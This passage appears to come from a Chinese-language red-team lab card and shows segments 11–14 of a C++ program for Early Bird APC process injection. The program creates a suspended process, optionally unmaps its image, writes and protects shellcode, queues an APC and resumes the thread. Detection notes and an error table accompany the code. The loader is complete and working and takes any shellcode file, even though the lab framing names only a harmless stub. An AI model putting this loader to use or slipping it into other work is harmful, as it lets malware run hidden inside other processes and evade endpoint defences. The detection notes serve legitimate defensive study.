        emit_log("WARN", "flush.warn", 0, "FlushInstructionCache failed; continue", err_win32("E_INTERNAL", GetLastError()));
    return 0;
}

// 在 ResumeThread 之前把桩入口排入挂起主线程的用户 APC 队列。
// 输入：opt.apc 选择 QueueUserAPC（Win32 封装，APC 只收 1 个参数）或 NtQueueApcThread（原生，APC 收 3 个参数）；
//       hThread 为挂起主线程句柄（来自 CreateProcessW，具备 THREAD_SET_CONTEXT）；remote_base 既作 APC 例程地址又作首参；
//       hexbuf 为调用方缓冲，本函数只读取不重写（其内容由上一次格式化决定）。
// 返回：0 成功（写 apc.queued）；失败按 nt_rc / win32_rc 返回 4（E_PERM）或 2（E_INTERNAL），
//       此时线程仍挂起且不会进入 ResumeThread，由调用方作用域内的 ChildGuard 终止子进程。
int queue_apc_before_resume(const Options& opt, HANDLE hThread, PVOID remote_base,
                            PfnNtQueueApcThread pNtQueueApcThread, const char (&hexbuf)[32]) {
    // 5) 在 ResumeThread 之前排入用户 APC。QueueUserAPC 的 dwData 与 NtQueueApcThread 的
    //    ApcArgument1 在 x64 下都进 rcx，均传 remote_base；两者都要求 THREAD_SET_CONTEXT，
    //    CreateProcessW 返回的 hThread 已具备。线程尚未开始运行时排队，启动时先执行该 APC。
    if (opt.apc == "nt") {
        // 原生分支：把桩地址同时写成 APC 例程（启动地址）与 ApcArgument1，另外两个参数传 nullptr；
        // 返回负数 NTSTATUS 时按 nt_rc 分档返回，日志记十六进制 NTSTATUS。
        using PfnApc = void (NTAPI*)(PVOID, PVOID, PVOID);
        const NTSTATUS st_apc = pNtQueueApcThread(hThread,
            reinterpret_cast<PfnApc>(reinterpret_cast<ULONG_PTR>(remote_base)),
            remote_base, nullptr, nullptr);
        if (!NtSuccess(st_apc)) { emit_log("ERROR", "apc.fail", nt_rc(st_apc),
                "NtQueueApcThread failed before ResumeThread", err_nt(nt_short(st_apc), st_apc)); return nt_rc(st_apc); }
    } else {
        // Win32 分支：pfnAPC 取 remote_base，dwData 同样传 remote_base；返回 FALSE 时按 GetLastError 分档。
        // 线程正在终止时 QueueUserAPC 可能返回 ERROR_GEN_FAILURE(31)，按 E_INTERNAL 处理。
        if (!QueueUserAPC(reinterpret_cast<PAPCFUNC>(reinterpret_cast<ULONG_PTR>(remote_base)),
                          hThread, reinterpret_cast<ULONG_PTR>(remote_base))) {
            const DWORD e = GetLastError();
            emit_log("ERROR", "apc.fail", win32_rc(e), "QueueUserAPC failed before ResumeThread", err_win32(win32_short(e), e));
            return win32_rc(e);
        }
    }
    // 记录入队成功与实际使用的 API 名；entry 直接拼入 hexbuf 的当前内容（调用方在 protect.ok 之后未再改写它，
    // 因此该字段沿用旧保护值的十六进制文本，例如 "4"），本函数不把 remote_base 重新格式化进 hexbuf。
    emit_log("INFO", "apc.queued", 0, std::string("user APC queued before resume: api=") +
             (opt.apc == "nt" ? "NtQueueApcThread" : "QueueUserAPC") + " entry=" + hexbuf);
    return 0;
}
```
条件：见卡头前提；本段另需进程具备 `PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION`（写与改保护）与 `THREAD_SET_CONTEXT`（排 APC），`hThread`/`hProcess` 来自 `CreateProcessW`；`<SHELLCODE_FILE>` 为自备无害桩，`--apc nt` 时 `NtQueueApcThread` 导出须解析成功。
检测/噪声：`WriteProcessMemory`/`VirtualProtectEx` 属跨进程写入与保护变更，Sysmon 无单独事件，依赖 ETW-TI 或 EDR 钩子观测；`QueueUserAPC` 不单独产生 Sysmon 事件；失败时写 `write.fail`/`protect.fail`/`flush.warn`/`apc.fail`。

### 12. 恢复主线程与等待子进程退出

本段完成注入链收尾：`ResumeThread` 返回 `(DWORD)-1` 时按 `win32_rc` 返回（`ChildGuard` 随后终止仍挂起的子进程），返回 1 记 `INFO`、返回 0 或大于 1 记 `WARN` 后继续；随后 `WaitForSingleObject(hProcess, wait_ms)` 若返回 `WAIT_OBJECT_0` 则取退出码、`disarm()` 守卫并返回 0（子进程入口点退出码非 0 只把 `child.exited` 记为 `WARN`，不改变注入链成功判定）；超时或等待失败时写 `child.wait`（`E_TIMEOUT` 或 `E_INTERNAL`），主动 `TerminateProcess` 自建子进程并等待 2 秒，写 `child.terminated` 后返回 2。

```cpp
// EarlyBird注入.cpp 第 12/14 段：恢复主线程、等待子进程退出并处理超时/异常终止

// 在 APC 已入队后恢复主线程并等待子进程结束，按结果决定是否把 ChildGuard 置为已确认退出。
// 输入：hThread/hProcess 为子进程主线程与进程句柄；guard 为本次子进程的守卫；opt.wait_ms 为等待上限；
//       opt.mode 只用于 child.exited 日志的补充说明。
// 返回：0 表示子进程在超时内退出且已读到退出码（退出码非 0 只记 WARN，仍算注入链成功）；
//       2 表示 ResumeThread 失败（实际按 win32_rc 返回 4/2）、GetExitCodeProcess 失败、等待超时（WAIT_TIMEOUT）
//       或等待失败（WAIT_FAILED）。返回非 0 时 ChildGuard 仍处于未解除状态，析构时终止尚存活的子进程。
int resume_and_wait_child(const Options& opt, HANDLE hThread, HANDLE hProcess, ChildGuard& guard) {
    // 6) ResumeThread 返回此前的挂起计数（正常为 1；(DWORD)-1 失败；>1 仍有外部挂起）。
    //    主线程启动后在 ntdll 初始化期间调用 NtTestAlert（或进入可告警等待）刷新 APC 队列，
    //    所以桩在 PE 入口点之前执行。本卡不改写线程上下文（那是 T1055.003 线程劫持）。
    const DWORD prev_suspend = ResumeThread(hThread);
    // 失败分支：线程仍挂起、APC 未投递；按 Win32 错误分档返回（4/E_PERM 或 2/E_INTERNAL），
    // 不在此处终止子进程，由 ChildGuard 析构统一 TerminateProcess 并关闭句柄。
    if (prev_suspend == static_cast<DWORD>(-1)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "thread.resume_fail", win32_rc(e), "ResumeThread failed", err_win32(win32_short(e), e));
        return win32_rc(e);  // ChildGuard 终止仍挂起的子进程
    }
    // 挂起计数为 1 属预期（INFO）；为 0（线程原本未挂起）或大于 1（还有外部挂起，线程不会立即运行）记 WARN，仍继续等待。
    emit_log(prev_suspend == 1 ? "INFO" : "WARN", "thread.resumed", 0,
             "ResumeThread previous suspend count=" + std::to_string(prev_suspend));
    // 7) 桩返回后 ntdll 继续初始化并进入 <PAYLOAD_PATH> 的入口点；等待子进程退出。
    //    超时或等待失败时主动终止自建子进程，避免残留，返回 2。
    const DWORD wait = WaitForSingleObject(hProcess, opt.wait_ms);
    if (wait == WAIT_OBJECT_0) {
        // 进程已退出：取退出码；GetExitCodeProcess 失败按 E_INTERNAL 返回 2，
        // 此时未 disarm，守卫析构对已终止进程再调用 TerminateProcess/WaitForSingleObject 属无害。
        DWORD exit_code = 0;
        if (!GetExitCodeProcess(hProcess, &exit_code)) {
            emit_log("ERROR", "child.exited", 2, "GetExitCodeProcess failed", err_win32("E_INTERNAL", GetLastError()));
            return 2;
        }
        // 进程已确认终止：先解除守卫（析构只关闭句柄），再以十六进制记录退出码；
        // exit_code 为 0 记 INFO，非 0 记 WARN；unmap 分支在 msg 末尾注明原映像已被移除，便于对照检测观测。
        guard.disarm();  // 进程已确认终止，析构只关闭句柄
        char hexbuf[32];
        std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", exit_code);
        emit_log(exit_code == 0 ? "INFO" : "WARN", "child.exited", 0,
                 std::string("child exited: code=") + hexbuf +
                     (opt.mode == "unmap" ? " (unmap branch: original image removed)" : ""));
        return 0;  // 子进程入口点退出码非 0 只记 WARN，不改变注入链成功判定
    }
    // 等待超时或返回 WAIT_FAILED：两种情况的 msg 与 err 不同（超时写 E_TIMEOUT 与毫秒数，失败写 Win32 错误码），
    // 退出码均为 2；TerminateProcess 只作用于本卡自建的子进程，随后等 2 秒确认并 disarm，避免析构重复终止。
    emit_log("ERROR", "child.wait", 2,
             wait == WAIT_TIMEOUT ? "child did not exit within wait_ms; terminating owned child"
                                  : "WaitForSingleObject failed; terminating owned child",
             wait == WAIT_TIMEOUT ? ("E_TIMEOUT: " + std::to_string(opt.wait_ms) + " ms")
                                  : err_win32("E_INTERNAL", GetLastError()));
    TerminateProcess(hProcess, 1); WaitForSingleObject(hProcess, 2000); guard.disarm();
    emit_log("WARN", "child.terminated", 2, "owned child terminated");
    return 2;
}
```
条件：见卡头前提；本段另需主线程已由第 11 段排入 APC，`--wait-ms` 在 100–600000 内；子进程是本卡以 `CREATE_SUSPENDED` 自建的自备测试程序，超时才由本段终止。
检测/噪声：`ResumeThread` 让挂起子进程开始运行，Sysmon 1/4688 已在此前的创建时刻记录；APC 在入口点之前执行，属跨进程执行链，需 ETW-TI/EDR 关联；失败时写 `thread.resume_fail`/`child.wait`/`child.terminated`，正常退出写 `thread.resumed` 与 `child.exited`。

### 13. 注入主链编排与挂起子进程创建

本段是整条链的编排者：`resolve_ntdll_exports` 成功后，构造只含 `CSKF_CHILD_LAB=1` 的 UTF-16LE 环境块（`\0\0` 双结尾）与带引号的命令行，用 `CreateProcessW(CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT)` 创建自备测试程序的挂起实例，随即用 `ChildGuard` 接管句柄并记 `process.created`（含 PID/TID、标志 `0x404` 与创建耗时），然后按顺序调用第 10–12 段的子函数完成读基址、分配、写入与保护、APC 入队、恢复与等待。任一子步骤返回非 0 即原样返回该退出码，剩余步骤不再执行，仍挂起的子进程由仍在外层作用域的 `ChildGuard` 在返回时终止；`CreateProcessW` 失败按 `win32_rc` 返回 1/2/4。

```cpp
// EarlyBird注入.cpp 第 13/14 段：注入主链编排与挂起子进程创建
// ---------- 注入主链 ----------

// 注入主链入口：解析 ntdll 导出 -> 以挂起状态创建自备测试程序 -> 依次调用第 10–12 段的子函数完成
// 读映像基址、分配远程内存、写入与改保护、APC 入队、恢复线程并等待退出。
// 输入：opt 为已完成四层合并与校验的选项；wpayload 为 <PAYLOAD_PATH> 的 UTF-16 路径；stub 为已读取的无害桩字节；
// 返回：0 成功（子进程正常退出，注入链完成）；非 0 为 CreateProcessW 或任一子步骤的退出码（1–4），
//       失败路径上 ChildGuard 析构负责终止尚未确认退出的子进程。
int run_inject(const Options& opt, const std::wstring& wpayload,
               const std::vector<std::uint8_t>& stub) {
    // 先解析 4 个 ntdll 导出；缺少必需导出时直接返回 2（此时尚未创建子进程，不涉及清理）。
    PfnNtQueryInformationProcess pNtQueryInformationProcess = nullptr;
    PfnNtReadVirtualMemory pNtReadVirtualMemory = nullptr;
    PfnNtUnmapViewOfSection pNtUnmapViewOfSection = nullptr;
    PfnNtQueueApcThread pNtQueueApcThread = nullptr;
    if (int rc = resolve_ntdll_exports(opt, pNtQueryInformationProcess, pNtReadVirtualMemory,
                                       pNtUnmapViewOfSection, pNtQueueApcThread)) return rc;
    // 自建 UTF-16LE 环境块："NAME=VALUE\0" 加额外一个 \0 结束（共四个 0 字节），
    // 与 CREATE_UNICODE_ENVIRONMENT 配合，避免继承本卡进程的 CSKF_* 配置。
    std::wstring env = L"CSKF_CHILD_LAB=1";
    env.push_back(L'\0'); env.push_back(L'\0');
    // 命令行用双引号包住完整路径，lpApplicationName 传 nullptr，由 CreateProcessW 从命令行首段定位可执行文件。
    std::wstring cmdline = L"\"" + wpayload + L"\"";  // CreateProcessW 可改写此缓冲区
    // STARTUPINFOW 必须填 cb（结构大小），其余字段清零表示默认桌面/标准句柄；PROCESS_INFORMATION 接收子进程与主线程句柄。
    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    // 记录创建开始时刻，仅用于 process.created 日志的 duration_ms。
    const DWORD t0 = GetTickCount();
    // CREATE_SUSPENDED(0x4)：主线程挂起计数 1，用户态尚未开始执行，留出读 PEB/写入/排 APC 的窗口。
    // CREATE_UNICODE_ENVIRONMENT(0x400)：声明 lpEnvironment 为 Unicode；不设此标志则会按 ANSI 解释。
    const DWORD flags = CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT;
    // lpApplicationName=nullptr；bInheritHandles=FALSE（不继承句柄）；lpEnvironment 指向自建 Unicode 环境块；
    // lpCurrentDirectory=nullptr（沿用本卡当前目录）。失败按 Win32 错误分档返回（1/2/4），此时未创建子进程。
    if (!CreateProcessW(nullptr, &cmdline[0], nullptr, nullptr, FALSE, flags,
                        &env[0], nullptr, &si, &pi)) {
        const DWORD e = GetLastError();
        emit_log("ERROR", "process.create_fail", win32_rc(e), "CreateProcessW failed", err_win32(win32_short(e), e));
        return win32_rc(e);
    }
    // 创建成功即接管两个句柄：此后任何返回路径都由守卫保证子进程不残留（除非已确认退出并 disarm）。
    ChildGuard guard(pi.hProcess, pi.hThread);  // 从创建成功这一刻起保证无残留
    char hexbuf[32];
    std::snprintf(hexbuf, sizeof(hexbuf), "0x%X", flags);
    // 记录子进程 PID/TID、创建标志（0x404 = CREATE_SUSPENDED|CREATE_UNICODE_ENVIRONMENT）与创建耗时（duration_ms）。
    // hexbuf 除本次格式化外还传给写入/改保护与 APC 入队两步：protect.ok 会把旧保护值写入该缓冲，
    // 随后 apc.queued 的 entry 字段直接沿用这份内容（与原实现一致，不改写为 remote_base）。
    emit_log("INFO", "process.created", 0, "suspended child created: pid=" +
             std::to_string(pi.dwProcessId) + " tid=" + std::to_string(pi.dwThreadId) + " flags=" + hexbuf,
             "", -1, static_cast<long long>(GetTickCount() - t0));
    // 以下按调用链顺序推进；任一步失败直接 return 该退出码，剩余步骤不执行，子进程保持挂起并由 guard 终止。
    PVOID image_base = nullptr;
    if (int rc = query_remote_image_base(pi.hProcess, pNtQueryInformationProcess, pNtReadVirtualMemory, image_base)) return rc;
    // 桩长度在写入、改保护、刷新三处共用；stub 已校验在 1 B–16 MiB，转 DWORD 不会截断。
    const DWORD bytes = static_cast<DWORD>(stub.size());
    PVOID remote_base = nullptr;
    // 按 --mode 分配远程内存；unmap 分支失败后原映像已不可恢复，仍按返回值结束并交给 guard 终止子进程。
    if (int rc = map_remote_memory(opt, pi.hProcess, image_base, bytes, pNtUnmapViewOfSection, remote_base)) return rc;
    // 写入桩并把页改为 PAGE_EXECUTE_READ；失败时不入队 APC、不恢复线程；旧保护值格式化进 hexbuf 供 apc.queued 沿用。
    if (int rc = write_and_protect_remote(pi.hProcess, remote_base, stub, bytes, hexbuf)) return rc;
    // 在恢复线程之前入队 APC（只读 hexbuf，不重新格式化）；失败时线程仍挂起，由 guard 终止。
    if (int rc = queue_apc_before_resume(opt, pi.hThread, remote_base, pNtQueueApcThread, hexbuf)) return rc;
    // 最后恢复线程并等待退出；返回值即本函数结果，guard 的 disarm 状态由 resume_and_wait_child 按实际结果维护。
    return resume_and_wait_child(opt, pi.hThread, pi.hProcess, guard);
}
```
条件：见卡头前提；本段另需 `<PAYLOAD_PATH>` 通过第 8 段静态校验、`<SHELLCODE_FILE>` 已读入，且本卡进程为 x64 并对自建子进程拥有完整访问权限；`--mode unmap` 不可回滚。
检测/噪声：`CreateProcessW(CREATE_SUSPENDED)` 产生 Sysmon 1（`ParentImage` 为本卡、`CommandLine` 为带引号的自备程序路径，事件 1 看不出挂起标志）与 4688；随后链路的 `NtReadVirtualMemory`、`VirtualAllocEx`/`NtUnmapViewOfSection`、`WriteProcessMemory`、`VirtualProtectEx`、APC 排队依赖 ETW-TI 或 EDR 观测，`unmap` 分支可能触发 Sysmon 25；不调用 `CreateRemoteThread` 与 `OpenProcess`，Sysmon 8/10 通常不产生。失败时写 `process.create_fail`，成功写 `process.created`。

### 14. 离线自检与程序入口

本段是文件末段：`run_selftest` 在 `--selftest` 时只输出 `selftest.begin`、`payload.loaded`、`shellcode.loaded`、`selftest.log`、`selftest.ok` 五行日志并返回 0，不创建子进程、不调用 NT API。`main` 先解析命令行，按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 确定配置入口并加载 JSON 层，再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并三个占位符，校验路径非空/合法 UTF-8/不超过 260 字符与 `log_level` 枚举后设置日志阈值；随后把路径转为 UTF-16，读入并静态校验 `<PAYLOAD_PATH>` 与 `<SHELLCODE_FILE>`，最后分派 `run_selftest` 或 `run_inject`，并用两个 `catch` 兜底未预期的 C++ 异常（记 `fatal` 返回 2）。

```cpp
// EarlyBird注入.cpp 第 14/14 段：离线自检与程序入口（配置合并、校验、分派自检或注入）

// --selftest 的落地函数：假定配置合并、PE 头与桩长度已在 main 中校验通过，这里只输出自检日志并返回 0。
// 输入：opt 为已合并选项；wpayload 为 UTF-16 路径（仅用于日志回显）；pe、stub 为已读入的字节；
// 输出：stderr 的 selftest.begin / payload.loaded / shellcode.loaded / selftest.log / selftest.ok 五行日志；
// 返回：固定 0；不创建子进程、不调用任何 NT API、不对目标做任何写入。
int run_selftest(const Options& opt, const std::wstring& wpayload,
                 const std::vector<std::uint8_t>& pe, const std::vector<std::uint8_t>& stub) {
    // begin：标明进入离线自检；随后两行记录已完成的静态校验结果（bytes 字段只记字节数，不记文件内容）。
    emit_log("INFO", "selftest.begin", 0, "selftest: config, payload PE header and stub validated");
    emit_log("INFO", "payload.loaded", 0, "payload PE verified: x64 PE32+", "", static_cast<long long>(pe.size()));
    emit_log("INFO", "shellcode.loaded", 0, "harmless stub loaded", "", static_cast<long long>(stub.size()));
    // 回显模式、APC 方式、等待超时与载荷路径，便于对照命令行/环境变量/JSON 的合并结果；路径经 wide_to_utf8 转回 UTF-8。
    emit_log("INFO", "selftest.log", 0, "config: mode=" + opt.mode + " apc=" + opt.apc +
             " wait_ms=" + std::to_string(opt.wait_ms) + " payload=" + wide_to_utf8(wpayload.c_str()));
    emit_log("INFO", "selftest.ok", 0, "selftest passed; no child process created");
    return 0;
}

}  // namespace

// 程序入口：解析命令行 -> 加载 JSON 并合并四层配置 -> 校验路径/日志级别 -> 读取并校验 PE 与桩 -> 分派自检或注入。
// 输入：argc/argv 命令行；输出：stderr 日志（JSON Lines），返回 0–4 退出码：
//   0 成功 / --help / --selftest 通过；1 参数、路径、显式配置问题或文件不存在；
//   2 内部错误与等待超时；3 JSON 或 PE/桩校验失败；4 权限不足。
// 失败分支：每一步失败都已在对应函数内写 fatal 或具体事件日志并返回对应退出码，main 原样透传。
int main(int argc, char** argv) {
    // 默认配置路径 ./cskf.json（D02 第 3.2 节）；explicit_cfg 标记命令行是否显式给了 --config。
    Options opt;
    std::string cfg = "./cskf.json";
    bool explicit_cfg = false, help = false;
    // 解析命令行：返回非 0 时若同时请求了帮助则打印用法并退出 0，否则直接透传错误码（parse_cli 失败恒为 1）。
    if (int rc = parse_cli(argc, argv, opt, cfg, explicit_cfg, help)) return help ? (print_usage(), 0) : rc;
    if (help) { print_usage(); return 0; }
    // D02 第 3.2 节配置入口：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT（此处默认值即 ./cskf.json）；
    // 显式 --config 优先，未显式指定时才看环境变量 CSKF_CONFIG。
    const std::string env_cfg = env_or("CSKF_CONFIG");
    if (!explicit_cfg && !env_cfg.empty()) cfg = env_cfg;
    // 配置路径先转 UTF-16（含空串/长度/UTF-8 校验），失败按 E_ARG 退出 1（此时尚未读取任何文件）。
    std::wstring wcfg;
    if (!utf8_to_wide(cfg, wcfg)) { emit_log("ERROR", "fatal", 1,
        "config path invalid UTF-8 or too long", "E_ARG: config path"); return 1; }
    // 读 JSON 层：默认路径不存在时返回 0（跳过该层），其余错误直接以 load_json_config 的退出码退出。
    JsonConfig jcfg;
    if (int rc = load_json_config(wide_to_utf8(wcfg.c_str()), explicit_cfg, jcfg)) return rc;
    // 未知字段只汇总记一次 WARN（只写计数，不打印字段名与值），不阻断流程。
    if (jcfg.unknown_count > 0) emit_log("WARN", "config.unknown", 0,
        "config: " + std::to_string(jcfg.unknown_count) + " unknown field(s) ignored");

    // 四层合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏。
    // <PAYLOAD_PATH> 按清单行命名，映射到 D02 的 payload_pe/CSKF_PAYLOAD_PE，并兼容 payload_path。
    const std::string env_payload = env_or("CSKF_PAYLOAD_PE", "CSKF_PAYLOAD_PATH");
    const std::string env_shellcode = env_or("CSKF_SHELLCODE_FILE");
    const std::string env_level = env_or("CSKF_LOG_LEVEL");
    // 每个占位符独立按可用来源取第一个有效值：命令行 has_* → 非空环境变量 → JSON has_* → 默认宏。
    const std::string payload = opt.has_payload ? opt.payload : (!env_payload.empty() ? env_payload :
        (jcfg.has_payload ? jcfg.payload : CSKF_PAYLOAD_PE_DEFAULT));
    const std::string shellcode = opt.has_shellcode ? opt.shellcode : (!env_shellcode.empty() ? env_shellcode :
        (jcfg.has_shellcode ? jcfg.shellcode : CSKF_SHELLCODE_FILE_DEFAULT));
    const std::string log_level = opt.has_log_level ? opt.log_level : (!env_level.empty() ? env_level :
        (jcfg.has_log_level ? jcfg.log_level : CSKF_LOG_LEVEL_DEFAULT));
    // 路径校验：不能为空、必须是合法 UTF-8 且不超过 260 字符（D02 第 2.4 节），任一不满足按 E_ARG 退出 1。
    if (payload.empty() || shellcode.empty() || !utf8_valid(payload) || !utf8_valid(shellcode) ||
        payload.size() > kMaxPathChars || shellcode.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "payload/shellcode path empty, invalid UTF-8 or >260", "E_ARG: path"); return 1; }
    // 日志级别必须是 D02 的四个枚举之一，否则 E_ARG 退出 1；通过后立即设置全局阈值，后续日志按此过滤。
    if (level_value(log_level.c_str()) < 0) {
        emit_log("ERROR", "fatal", 1, "log_level must be DEBUG, INFO, WARN or ERROR", "E_ARG: log_level"); return 1; }
    g_log_level = level_value(log_level.c_str());
    // config.loaded：汇总模式、APC 方式、等待超时、日志级别与载荷路径；路径是靶场占位值，不写任何凭据。
    emit_log("INFO", "config.loaded", 0, "config loaded: mode=" + opt.mode + " apc=" + opt.apc +
             " wait_ms=" + std::to_string(opt.wait_ms) + " log_level=" + log_level + " payload=" + payload);

    // 路径转 UTF-16 供宽字符文件 API 使用；失败（正常情况下已被上一步校验挡住）按 E_ARG 退出 1。
    std::wstring wpayload, wshellcode;
    if (!utf8_to_wide(payload, wpayload) || !utf8_to_wide(shellcode, wshellcode)) {
        emit_log("ERROR", "fatal", 1, "path conversion to UTF-16 failed", "E_ARG: path"); return 1; }
    // 读取 <PAYLOAD_PATH>（≤64 MiB，按 E_NOT_FOUND/E_PERM/E_VERIFY/E_INTERNAL 返回），再静态校验 PE32+ x64 头；
    // 不满足按 E_VERIFY 退出 3，此时尚未创建子进程。
    std::vector<std::uint8_t> pe_bytes, stub_bytes;
    if (int rc = read_limited_file(wpayload, kMaxPayloadBytes, pe_bytes, "payload_pe")) return rc;
    if (!pe_is_x64(pe_bytes)) { emit_log("ERROR", "fatal", 3,
        "payload is not a PE32+ x64 image (MZ/PE/0x8664/0x20B)", "E_VERIFY: PE architecture"); return 3; }
    emit_log("INFO", "payload.loaded", 0, "payload PE verified: x64 PE32+", "", static_cast<long long>(pe_bytes.size()));
    // 读取 <SHELLCODE_FILE>（1 B–16 MiB），只校验长度不解析内容；日志只记长度，不记字节内容。
    if (int rc = read_limited_file(wshellcode, kMaxShellcodeBytes, stub_bytes, "shellcode")) return rc;
    emit_log("INFO", "shellcode.loaded", 0, "harmless stub loaded", "", static_cast<long long>(stub_bytes.size()));

    // 分派：--selftest 只输出自检日志（不创建子进程）；否则进入注入主链。
    if (opt.selftest) return run_selftest(opt, wpayload, pe_bytes, stub_bytes);
    // try 块覆盖 run_inject 全程：标准异常与其他异常都记 fatal 并返回 2；
    // 栈展开时 run_inject 内的 ChildGuard 析构已对未确认退出的子进程调用 TerminateProcess，不会留下挂起残留。
    try { return run_inject(opt, wpayload, stub_bytes); }
    catch (const std::exception& e) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2;
    }
}
```
条件：见卡头前提；本段另需配置层合法（JSON 可无）、路径与文件通过校验；`--selftest` 只做静态检查，正常注入路径需满足第 13 段的全部前提。
检测/噪声：`--selftest` 只写 stderr 日志，不创建子进程、不调用 NT API，无目标侧行为；正常路径由第 13 段产生进程创建与后续链路遥测；本段还会写 `fatal`、`config.load`、`config.unknown`、`payload.loaded`/`shellcode.loaded` 等日志。

## 预期行为与失败分支

正常链路：`parse_cli` 与四层配置合并 → 读取并校验 `<PAYLOAD_PATH>`（MZ/PE/x64/PE32+，≤64 MiB）与 `<SHELLCODE_FILE>`（1 B–16 MiB）→ `CreateProcessW(CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT)` 创建挂起子进程（`process.created`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 返回 `0x30` 字节且 `PebBaseAddress` 非空（`peb.ok`）→ `NtReadVirtualMemory(PebBaseAddress + 0x10)` 读回 8 字节页对齐 `ImageBaseAddress`（`imagebase.ok`）→ `--mode alloc` 时 `VirtualAllocEx` 分配 `PAGE_READWRITE`，`--mode unmap` 时先 `NtUnmapViewOfSection` 再在原基址分配 → `WriteProcessMemory` 写入全部桩字节并核对长度（`write.ok`）→ `VirtualProtectEx(PAGE_EXECUTE_READ)`（`protect.ok`）→ `FlushInstructionCache` → `QueueUserAPC` 或 `NtQueueApcThread` 在 `ResumeThread` 之前入队（`apc.queued`）→ `ResumeThread` 返回 1（`thread.resumed`）→ `WaitForSingleObject(hProcess, wait_ms)` 返回 `WAIT_OBJECT_0`，读取子进程退出码（`child.exited`）→ `ChildGuard` 关闭线程与进程句柄，程序退出 0。3 字节 `31 C0 C3` 桩执行后返回，ntdll 继续初始化并运行 `<PAYLOAD_PATH>` 入口点；子进程退出码由自备测试程序决定，非 0 只记 `WARN`，不改变注入链成功判定。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 参数未知、缺值、`--mode`/`--apc` 非法、`--wait-ms` 越界或非十进制 | 配置阶段拒绝；不创建子进程 | 1 | `E_ARG`（`fatal`） |
| `--config` 显式指定但不存在或不可读 | 按 D02 第 3.2 节记 `E_ARG`，不创建子进程 | 1 | `E_ARG`（`config.load`） |
| 默认 `./cskf.json` 不存在 | 跳过 JSON 层，用环境变量与编译宏继续 | — | 无错误 |
| JSON 空文件、>1 MiB、UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象或尾部有多余内容 | 严格解析器拒绝，不创建子进程 | 3 | `E_JSON`（`config.load`） |
| JSON 已知字段类型不符（如 `shellcode_file` 是数字）或 `payload_pe`/`payload_path` 同时出现 | 不创建子进程 | 3 | `E_VERIFY`（`config.load`） |
| 未知 JSON 字段 | 忽略并按 JSON 语法跳过其值，只记一次计数告警，不打印字段值 | 0 | `WARN`（`config.unknown`） |
| `<PAYLOAD_PATH>` 或 `<SHELLCODE_FILE>` 不存在 | 读文件前未创建子进程 | 1 | `E_NOT_FOUND`（`fatal`） |
| 路径为空、非法 UTF-8 或超过 260 字符；`log_level` 非枚举 | 校验阶段拒绝，不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 文件读取被拒（`ERROR_ACCESS_DENIED`） | 未创建子进程 | 4 | `E_PERM`（`fatal`） |
| `<PAYLOAD_PATH>` 不是 MZ/PE、机器类型非 `0x8664` 或非 PE32+ 魔数 `0x20B` | 静态头校验拒绝；挡住 WOW64/32 位目标 | 3 | `E_VERIFY`（`fatal`） |
| `<SHELLCODE_FILE>` 为空或超过 16 MiB；`<PAYLOAD_PATH>` 超过 64 MiB | 按 `GetFileSizeEx` 结果直接拒绝 | 3 | `E_VERIFY`（`fatal`） |
| `CreateProcessW` 失败：`ERROR_FILE_NOT_FOUND`、`ERROR_PATH_NOT_FOUND`、`ERROR_INVALID_PARAMETER` | 未创建子进程 | 1 | `E_NOT_FOUND`/`E_ARG`（`process.create_fail`） |
| `CreateProcessW` 失败：`ERROR_ACCESS_DENIED` | 未创建子进程 | 4 | `E_PERM`（`process.create_fail`） |
| `NtQueryInformationProcess` 返回 `STATUS_ACCESS_DENIED`(`0xC0000022`) 或其他错误 NTSTATUS | `ChildGuard` 终止挂起子进程并关闭句柄 | 4 或 2 | `E_PERM`/`E_INTERNAL`（`pbi.fail`） |
| `ReturnLength != 0x30` 或 `PebBaseAddress == NULL` | 视作结构体偏移与目标版本不符，终止挂起子进程 | 3 | `E_VERIFY`（`pbi.fail`） |
| `NtReadVirtualMemory(PEB+0x10)` 失败、短读、`ImageBaseAddress` 为空或非页对齐 | 终止挂起子进程 | 3/4/2 | 按 NTSTATUS 归类（`peb.fail`） |
| `NtUnmapViewOfSection` 失败（仅 `--mode unmap`） | 原映像仍在，终止挂起子进程；不降级为 `alloc` | 4 或 2 | `E_PERM`/`E_INTERNAL`（`unmap.fail`） |
| `VirtualAllocEx` 失败：`ERROR_ACCESS_DENIED` | 终止挂起子进程 | 4 | `E_PERM`（`alloc.fail`） |
| `VirtualAllocEx` 失败：其他错误；或 `--mode unmap` 返回地址不等于原 `ImageBaseAddress` | 终止挂起子进程；`unmap` 分支不可回滚 | 2 或 3 | `E_INTERNAL`/`E_VERIFY`（`alloc.fail`） |
| `WriteProcessMemory` 失败或 `written < payload_bytes`（短写） | 终止挂起子进程，不入队 APC、不恢复线程 | 4/2/3 | `E_PERM`/`E_INTERNAL`/`E_VERIFY`（`write.fail`） |
| `VirtualProtectEx(PAGE_EXECUTE_READ)` 失败 | 页保持 `PAGE_READWRITE`，终止挂起子进程，不入队 APC | 4 或 2 | `E_PERM`/`E_INTERNAL`（`protect.fail`） |
| `FlushInstructionCache` 失败 | 仅记 `WARN`，继续排队 APC | 0 | `WARN`（`flush.warn`） |
